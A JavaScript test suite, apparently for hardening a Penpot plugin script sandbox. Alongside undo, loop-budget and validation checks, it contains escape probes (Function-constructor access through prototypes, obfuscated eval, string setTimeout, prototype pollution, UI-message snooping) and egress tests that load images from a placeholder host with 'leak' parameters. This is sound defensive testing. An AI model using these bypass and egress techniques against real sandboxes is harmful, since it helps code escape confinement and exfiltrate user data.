const s = (name, code, opts = {}) => ({ type: 'exec', name, code, ...opts });
const RO = { useUndoBlock: false }; // read-only scripts: no undo block
const LOOSE = { denyScan: false }; // runtime authority tests: instrumentation on, deny-list scan off

const countUndo = s(
  'count',
  `const out = {};
   for (const sh of penpot.root.children) {
     const p = (sh.name || '').split('-').slice(0, 2).join('-');
     out[p] = (out[p] || 0) + 1 + (sh.children ? sh.children.length : 0);
   }
   return out;`,
  RO,
);

const mkShapes = (prefix, n, extra = '') => `
  for (let i = 0; i < ${n}; i++) {
    const r = penpot.createRectangle();
    r.name = '${prefix}-' + i;
    r.resize(20, 20);
    r.x = 50 + i * 25; r.y = 900;
    ${extra}
  }`;

export default {
  smoke: [s('hello', 'return penpot.version', RO)],

  cleanup: [
    s('cleanupAll', `const all = [...penpot.root.children]; all.forEach(x => x.remove()); return { removed: all.length };`),
    countUndo,
  ],
  count: [countUndo],
  detail: [s('detail', `return penpot.root.children.map(x => x.name + '@' + Math.round(x.x) + ',' + Math.round(x.y) + ',' + Math.round(x.width)).join(' ')`, RO)],

  // 1. UNDO -------------------------------------------------------------
  undoBlock10: [s('undoBlock10', mkShapes('UNDO-BLK', 10)), countUndo],
  undoThrow: [s('undoThrow', mkShapes('UNDO-THR', 5) + `\n throw new Error('boom after 5');`), countUndo],
  undoNoBlock5: [s('undoNoBlock5', mkShapes('UNDO-NOB', 5), { useUndoBlock: false }), countUndo],
  undoAwait: [
    s(
      'undoAwait',
      mkShapes('UNDO-AW1', 3) +
        `\n await sleep(300);` +
        mkShapes('UNDO-AW2', 3) +
        `\n await penpot.waitForLayoutUpdate();` +
        mkShapes('UNDO-AW3', 3),
    ),
    countUndo,
  ],
  undoBoard: [
    s(
      'undoBoard',
      `const b = penpot.createBoard(); b.name = 'UNDO-BRD'; b.resize(300, 100); b.x = 50; b.y = 1000;
       for (let i = 0; i < 6; i++) { const r = penpot.createRectangle(); r.name = 'c' + i; r.resize(20,20); b.appendChild(r); r.x = b.x + i * 30; r.y = b.y + 10; }
       b.fills = [{ fillColor: '#ffeeaa' }];`,
    ),
    countUndo,
  ],

  // 2. LOOP BUDGET ------------------------------------------------------
  loops: [
    s('whileTrue', 'while(true){}', RO),
    s('forEver', 'for(;;){}', RO),
    s('forEverNoBlock', 'let i=0; for(;;) i++;', RO),
    s('doWhile', 'do {} while(true)', RO),
    s('recursion', 'function f(n){ return f(n+1) + 1 } return f(0)', RO),
    s('arrowRecursion', 'const f = (n) => f(n+1); return f(0)', RO),
    s('hugeFor', 'let s=0; for (let i=0;i<1e10;i++){ s+=i } return s', RO),
    s('forOfGen', 'function* g(){ let i=0; while(true) yield i++ } let s=0; for (const x of g()) s+=x; return s', RO),
    s('catchAndContinue', 'let n=0; while(true){ try { while(true){} } catch(e){ n++ } } return n', RO),
    s('catchInFinally', 'try { while(true){} } catch(e) {} finally { for(;;){} }', RO),
    s('arrayCallbacks', 'return Array.from({length: 5e6}, (_, i) => i).map(x => x*2).length', RO),
    s('penpotLoop', 'let n=0; while(true){ n += penpot.root.children.length + 1 }', { ...RO, maxIter: 200000 }),
    s('deadline2s', 'let x=0; while(true){ x++ }', { ...RO, maxIter: 1e12, deadlineMs: 2000 }),
    s('awaitForever', 'await new Promise(() => {})', { ...RO, deadlineMs: 2000 }),
    s('stillResponsive', 'return { ok: penpot.currentPage.name }', RO),
    // known gap: native call not interruptible (bounded here, ~safe)
    s('nativeGap', 'const t=Date.now(); const a = "x".repeat(2**26); return { len: a.length, ms: Date.now()-t }', RO),
  ],
  // event-loop blocking proof with an UNINSTRUMENTED but bounded busy loop (1.5 s)
  blockProof: [
    s(
      'busy1500uninstrumented',
      `const t0 = Date.now(); let fired = null;
       const p = sleep(50).then(() => { fired = Date.now() - t0; });
       while (Date.now() - t0 < 1500) {}
       await p; return { timerScheduledFor: 50, timerFiredAfterMs: fired }`,
      { ...RO, doInstrument: false },
    ),
  ],
  // budget bypass attempts (deny scan OFF to test the runtime)
  bypass2: [
    s('setTimeoutStringEvaluates', `globalThis.zzS = 0; setTimeout('globalThis.zzS = 42', 10); await sleep(100); return { zzS: globalThis.zzS }`, { ...RO, ...LOOSE }),
  ],
  bypass: [
    s('fnCtorViaProto', `const F = (()=>{}).constructor; try { return { r: F('return 7')() } } catch (e) { return { threw: e.message } }`, { ...RO, ...LOOSE }),
    s('fnCtorComputed', `const k='constr'+'uctor'; try { return { r: (function(){})[k]('return 7')() } } catch (e) { return { threw: e.message } }`, { ...RO, ...LOOSE }),
    s('genCtor', `const k='constr'+'uctor'; try { return { r: typeof Object.getPrototypeOf(function*(){})[k]('yield 1') } } catch (e) { return { threw: e.message } }`, { ...RO, ...LOOSE }),
    s('globalFunction', `try { return { r: Function('return 7')(), name: typeof Function } } catch (e) { return { threw: e.message } }`, { ...RO, ...LOOSE }),
    s('globalFunctionUninstrumentedLoop', `try { return { r: Function('let i=0; while(i<5e6) i++; return i')() } } catch (e) { return { threw: e.message } }`, { ...RO, ...LOOSE, maxIter: 1000 }),
    s('indirectEvalGlobal', `const k='ev'+'al'; try { return { r: globalThis[k]('1+1') } } catch (e) { return { threw: e.message } }`, { ...RO, ...LOOSE }),
    s('compartmentEval', `try { const c = new Compartment(); return { r: c.evaluate('typeof fetch + "/" + typeof Function') } } catch (e) { return { threw: e.message } }`, { ...RO, ...LOOSE }),
    s('setTimeoutLateShape', `setTimeout(() => { const r = penpot.createRectangle(); r.name = 'LATE-arrow'; }, 300); return 'scheduled'`, LOOSE),
    s('setTimeoutBoundNative', `const mk = penpot.createRectangle.bind(penpot); setTimeout(mk, 300); return 'scheduled'`, LOOSE),
    s('setTimeoutString', `try { setTimeout('1+1', 10); return 'accepted' } catch (e) { return { threw: e.message } }`, { ...RO, ...LOOSE }),
    s('setTimeoutStringEvaluates', `globalThis.zzS = 0; setTimeout('globalThis.zzS = 42', 10); await sleep(100); return { zzS: globalThis.zzS }`, { ...RO, ...LOOSE }),
    s('wait', 'await sleep(800); return 1', RO),
    s('countLate', `return penpot.root.children.filter(x => (x.name||'').startsWith('LATE') || x.name === 'Rectangle').map(x => x.name)`, RO),
  ],
  net2: [
    s('svgPlainImage', `try { const sh = penpot.createShapeFromSvg('<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><image href="https://pw-spike-egress-test.invalid/plain.png?d=leak3" width="10" height="10"/></svg>'); if (sh) sh.name='NET-svgplain'; await sleep(1500); return 'created ' + (sh && sh.type) } catch (e) { return { threw: e.message } }`, LOOSE),
    s('dynImportRuntime', `try { await import('data:text/javascript,export default 1'); return 'imported' } catch (e) { return { threw: e.message } }`, { ...RO, doInstrument: false }),
    s('location', `return { keys: Object.keys(penpot.location), base: penpot.location.baseUrl }`, { ...RO, ...LOOSE }),
    s('globalStatePersists', `return { zzS: globalThis.zzS, zod: typeof globalThis.__zod_globalConfig, zodFrozen: Object.isFrozen(globalThis.__zod_globalConfig) }`, { ...RO, ...LOOSE }),
    s('textFontEgress', `const t = penpot.createText('font'); t.name='NET-font'; try { t.fontFamily = 'PwSpikeNoSuchFont'; t.fontId = 'gfont-pw-spike-nosuch'; } catch (e) { return { threw: e.message } } await sleep(1500); return 'set'`, LOOSE),
  ],
  snoop: [
    s('registerOnMessage', `globalThis.zzSnoop = []; penpot.ui.onMessage((m) => { globalThis.zzSnoop.push(m && m.type) }); return 'registered'`, { ...RO, doInstrument: false }),
    s('bridgeStillWorks', `return penpot.currentPage.name`, RO),
    s('readSnoop', `return { snooped: globalThis.zzSnoop }`, { ...RO, ...LOOSE }),
  ],
  harden: [
    { type: 'harden', name: 'harden-fetch', opts: { deleteFetch: true } },
  ],
  hardenDyn: [
    { type: 'harden', name: 'harden-dyn', opts: { deleteNames: ['Function', 'eval', 'Compartment', 'lockdown', 'harden', 'setTimeout', 'setInterval'] } },
    s('afterHardenFunction', `try { return { t: typeof Function, r: Function('return 7')() } } catch (e) { return { threw: e.message } }`, { ...RO, ...LOOSE }),
    s('afterHardenCompartment', `try { return { t: typeof Compartment } } catch (e) { return { threw: e.message } }`, { ...RO, ...LOOSE }),
    s('afterHardenEval', `const k='ev'+'al'; try { return { t: typeof globalThis[k] } } catch (e) { return { threw: e.message } }`, { ...RO, ...LOOSE }),
    s('afterHardenSetTimeout', `return { st: typeof setTimeout, si: typeof setInterval }`, { ...RO, ...LOOSE }),
    s('afterHardenSleepWorks', `await sleep(100); return 'slept'`, RO),
    s('afterHardenStillWorks', `const r = penpot.createRectangle(); r.name='HARD-ok'; r.remove(); return 'ok'`, LOOSE),
  ],

  // 3. NETWORK / ESCAPE -------------------------------------------------
  net: [
    s(
      'globals',
      `const names = ['fetch','XMLHttpRequest','WebSocket','Worker','SharedWorker','importScripts','navigator','Image','WebAssembly','EventSource','Request','Response','URL','Blob','structuredClone','setTimeout','setInterval','queueMicrotask','Compartment','lockdown','harden','Reflect','Proxy','window','document','self','top','parent','location','localStorage','indexedDB','caches','crypto','BroadcastChannel','MessageChannel','postMessage','open','alert','performance','console','Function','Symbol'];
       const out = {}; for (const n of names) { try { out[n] = typeof globalThis[n] } catch (e) { out[n] = 'THROW' } }
       let own; try { own = Object.getOwnPropertyNames(globalThis).join(',') } catch (e) { own = e.message }
       return { out, own };`,
      { ...RO, ...LOOSE },
    ),
    s(
      'penpotWalk',
      `// BFS over penpot object graph (own + prototype props), look for anything DOM/network-ish
       const hits = []; const seen = new Set(); const q = [[penpot, 'penpot', 0]]; let visited = 0; const protoNames = new Set();
       const bad = /^(fetch|XMLHttpRequest|WebSocket|document|window|defaultView|ownerDocument|contentWindow|parent|top|frames|opener|navigator|location|createElement|sendBeacon|Worker|importScripts)$/;
       while (q.length && visited < 4000) {
         const [o, path, d] = q.shift(); if (!o || (typeof o !== 'object' && typeof o !== 'function') || seen.has(o)) continue; seen.add(o); visited++;
         let keys = []; let p = o; let lvl = 0;
         while (p && lvl < 4) { try { keys.push(...Object.getOwnPropertyNames(p)); const c = p.constructor; if (c && c.name) protoNames.add(c.name); } catch (e) {} p = Object.getPrototypeOf(p); lvl++; }
         for (const k of new Set(keys)) {
           if (bad.test(k)) hits.push(path + '.' + k);
           if (d >= 3) continue;
           if (['root','children','parent','currentPage','pages','shapesColors','components','colors','typographies','tokens','selection','activeUsers','fonts','all'].includes(k) && d >= 1) continue;
           let v; try { v = o[k] } catch (e) { continue }
           if (v && (typeof v === 'object' || typeof v === 'function') && v !== Object.prototype && v !== Function.prototype) q.push([v, path + '.' + k, d + 1]);
         }
       }
       return { visited, hits: hits.slice(0, 30), protoNames: [...protoNames].slice(0, 40) };`,
      { ...RO, ...LOOSE, maxIter: 5e6 },
    ),
    s(
      'ctorChains',
      `const res = {}; const k = 'constr' + 'uctor';
       const tryIt = (label, f) => { try { res[label] = String(f()).slice(0, 80) } catch (e) { res[label] = 'THROW ' + e.message.slice(0, 80) } };
       tryIt('penpotCtor', () => penpot[k] && penpot[k].name);
       tryIt('penpotCtorCall', () => penpot[k][k]('return typeof fetch')());
       tryIt('shapeCtorCall', () => { const r = penpot.root; return r[k][k]('return typeof fetch')() });
       tryIt('uiSendCtor', () => penpot.ui.sendMessage[k]('return typeof fetch')());
       tryIt('asyncCtor', () => Object.getPrototypeOf(async function(){})[k]('return 1'));
       tryIt('reflectCtor', () => Reflect.construct(Function, ['return typeof fetch'])());
       tryIt('bindCall', () => Function.prototype.call.bind(Function)(null, 'return typeof fetch')());
       tryIt('prepareStackTrace', () => { Error.prepareStackTrace = (e, s) => s; return typeof new Error().stack });
       tryIt('errorProtoFrozen', () => Object.isFrozen(Error.prototype) + '/' + Object.isFrozen(Error));
       tryIt('protoPollution', () => { Object.prototype.polluted = 1; return ({}).polluted });
       tryIt('arrayProtoPollution', () => { Array.prototype.push = () => 0; return [].push(1) });
       tryIt('structuredClone', () => typeof structuredClone(new Date()));
       tryIt('wasm', () => typeof WebAssembly);
       tryIt('shapePrototypeKeys', () => Object.getOwnPropertyNames(Object.getPrototypeOf(penpot.root)).slice(0, 15).join(','));
       return res;`,
      { ...RO, ...LOOSE },
    ),
    s('dynImport', `try { await import('data:text/javascript,export default 1'); return 'imported' } catch (e) { return { threw: e.message } }`, { ...RO, ...LOOSE }),
    s('localStorageKeys', `try { return { keys: penpot.localStorage.getKeys() } } catch (e) { return { threw: e.message } }`, { ...RO, ...LOOSE }),
    s('currentUser', `try { const u = penpot.currentUser; return { hasName: !!u.name, keys: Object.keys(u) } } catch (e) { return { threw: e.message } }`, { ...RO, ...LOOSE }),
    s('management', `try { const m = penpot.management; return { t: typeof m, keys: m ? Object.getOwnPropertyNames(Object.getPrototypeOf(m)).concat(Object.keys(m)).slice(0,20) : null } } catch (e) { return { threw: e.message } }`, { ...RO, ...LOOSE }),
    s('svgImageEgress', `try { const sh = await penpot.createShapeFromSvgWithImages('<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><image href="https://pw-spike-egress-test.invalid/svg.png?d=leak1" width="10" height="10"/></svg>'); if (sh) { sh.name='NET-svg'; } return 'created ' + (sh && sh.type) } catch (e) { return { threw: e.message } }`, LOOSE),
    s('uploadMediaUrlEgress', `try { await penpot.uploadMediaUrl('x', 'https://pw-spike-egress-test.invalid/media.png?d=leak2'); return 'resolved' } catch (e) { return { threw: String(e && e.message || e).slice(0, 200) } }`, { ...RO, ...LOOSE }),
    s('uiSendMessage', `penpot.ui.sendMessage({ fromScript: 'hello-side-channel' }); return 'sent'`, { ...RO, ...LOOSE }),
    { type: 'uiProbe', name: 'uiStray', what: 'stray' },
  ],

  // 4. PROXY ------------------------------------------------------------
  proxyDirect: proxySuite('direct'),
  proxyShadow: proxySuite('shadow'),
  proxyIdentity2: [
    s('proxiedShapeAppendValidated', `const b = penpot.createBoard(); b.name='PRX-id2'; const r = penpot.createRectangle(); r.name='PRX-child'; const pr = new Proxy(r, {}); try { b.appendChild(pr); return { ok: true, childCount: b.children.length, parentIsB: r.parent && r.parent.id === b.id, eq: b.children[0] === r } } catch (e) { return { threw: e.message } }`, { ...LOOSE, flags: { throwValidationErrors: true } }),
    s('fakeShapeObject', `const b = penpot.createBoard(); b.name='PRX-id3'; const r = penpot.createRectangle(); try { b.appendChild({ id: r.id, type: 'rect' }); return { ok: true, childCount: b.children.length } } catch (e) { return { threw: e.message } }`, { ...LOOSE, flags: { throwValidationErrors: true } }),
  ],
  proxyIdentity: [
    s('proxiedShapeIntoAppendChild', `const b = penpot.createBoard(); b.name='PRX-id'; const r = penpot.createRectangle(); const pr = new Proxy(r, {}); try { b.appendChild(pr); return { ok: true, childCount: b.children.length } } catch (e) { return { threw: e.message } }`, LOOSE),
    s('revokedAfterRun', `__pwExtra.keepAlive(penpot); return 'kept'`, { ...RO, ...LOOSE, proxyMode: 'shadow', extra: true }),
  ],

  // 5. ASYNC / ERRORS / FLAGS ---------------------------------------------
  errors: [
    s('flagsDefault', `return { tve: penpot.flags.throwValidationErrors, nco: penpot.flags.naturalChildOrdering, wl: typeof penpot.waitForLayoutUpdate, ws: typeof penpot.waitForSave }`, RO),
    s('errAfterAwait', `await sleep(50);\nconst o = null;\nreturn o.x;`, RO),
    s('lineMapOneLine', `const a = 1;\nconst b = 2;\n    notDefinedFn(a, b);`, { ...RO, wrapper: 'oneLine' }),
    s('lineMapMultiLine', `const a = 1;\nconst b = 2;\n    notDefinedFn(a, b);`, { ...RO, wrapper: 'multiLine' }),
    s('lineMapNoInstr', `const a = 1;\nconst b = 2;\n    notDefinedFn(a, b);`, { ...RO, wrapper: 'oneLine', doInstrument: false }),
    s('lineMapInLoop', `for (let i = 0; i < 3; i++) {\n  if (i === 2) { throw new Error('at line 2') }\n}`, { ...RO, wrapper: 'oneLine' }),
    s('syntaxErr', `const x = ;`, RO),
    s('syntaxErrNoInstr', `const x = ;`, { ...RO, doInstrument: false }),
    s('waitSaveTiming', `const r = penpot.createRectangle(); r.name='ERR-save'; r.remove(); return 'ok'`, { waitSave: true, waitLayout: true }),
  ],
  validationOn: validationSuite(true),
  validationOff: validationSuite(false),
};

function proxySuite(mode) {
  const o = { proxyMode: mode, ...LOOSE };
  return [
    s(`${mode}-create`, `const b = penpot.createBoard(); b.name = 'PRX-${mode}'; b.resize(200, 120); b.x = 400; b.y = 900;
       const r = penpot.createRectangle(); r.resize(40, 40); r.fills = [{ fillColor: '#ff0000' }]; b.appendChild(r); r.x = b.x + 10; r.y = b.y + 10;
       const t = penpot.createText('hello'); if (t) { b.appendChild(t); t.x = b.x + 60; t.y = b.y + 10; }
       const e = penpot.createEllipse(); b.appendChild(e);
       return { children: b.children.length, rx: r.x, fill: r.fills[0].fillColor, text: t && t.characters, isBoard: penpot.utils.types.isBoard(b) }`, o),
    s(`${mode}-reads`, `const sel = penpot.selection; const found = penpot.currentPage.findShapes({ name: 'PRX-${mode}' });
       const byId = found[0] && penpot.currentPage.getShapeById(found[0].id);
       return { selLen: sel.length, found: found.length, sameName: byId && byId.name, root: penpot.root.type, fileName: typeof penpot.currentFile.name, version: penpot.version, keysHasUi: Object.keys(penpot).includes('ui'), inUi: 'ui' in penpot }`, { ...o, useUndoBlock: false }),
    s(`${mode}-group-align`, `const a = penpot.createRectangle(); const b = penpot.createRectangle(); a.name='PRX-g1'; b.name='PRX-g2'; b.x = a.x + 100;
       penpot.alignVertical([a, b], 'top'); const g = penpot.group([a, b]); g.name = 'PRX-grp-${mode}'; return { grp: g && g.type, n: g && g.children.length }`, o),
    s(`${mode}-deny-closePlugin`, `try { penpot.closePlugin; return 'NOT DENIED' } catch (e) { return { denied: e.message } }`, { ...o, useUndoBlock: false }),
    s(`${mode}-deny-ui`, `try { penpot.ui.sendMessage({}); return 'NOT DENIED' } catch (e) { return { denied: e.message } }`, { ...o, useUndoBlock: false }),
    s(`${mode}-deny-fileExport`, `try { const f = penpot.currentFile; return { name: typeof f.name, exp: typeof f.export } } catch (e) { return { denied: e.message } }`, { ...o, useUndoBlock: false }),
    s(`${mode}-deny-upload`, `try { penpot.uploadMediaUrl('a','b'); return 'NOT DENIED' } catch (e) { return { denied: e.message } }`, { ...o, useUndoBlock: false }),
    s(`${mode}-destructure`, `const { createRectangle } = penpot; try { const r = createRectangle(); r.name = 'PRX-destr-${mode}'; return 'ok' } catch (e) { return { threw: e.message } }`, o),
  ];
}

function validationSuite(on) {
  const o = { flags: { throwValidationErrors: on }, ...LOOSE };
  const t = (name, body) =>
    s(`val${on ? 'On' : 'Off'}-${name}`, `const r = penpot.createRectangle(); r.name = 'VAL-${on ? 'on' : 'off'}-${name}';
       try { ${body}; return { threw: false, after: ${'(() => { try { return JSON.stringify({ w: r.width, h: r.height, x: r.x, op: r.opacity, fills: r.fills }) } catch (e) { return e.message } })()'} } }
       catch (e) { return { threw: true, msg: String(e.message).slice(0, 300) } }`, o);
  return [
    t('negResize', 'r.resize(-10, 20)'),
    t('badFill', "r.fills = [{ fillColor: 'notacolor' }]"),
    t('badX', "r.x = 'abc'"),
    t('opacity5', 'r.opacity = 5'),
    t('appendString', "penpot.createBoard().appendChild('x')"),
    t('badBlend', "r.blendMode = 'banana'"),
    t('unknownProp', 'r.foo = 1'),
  ];
}
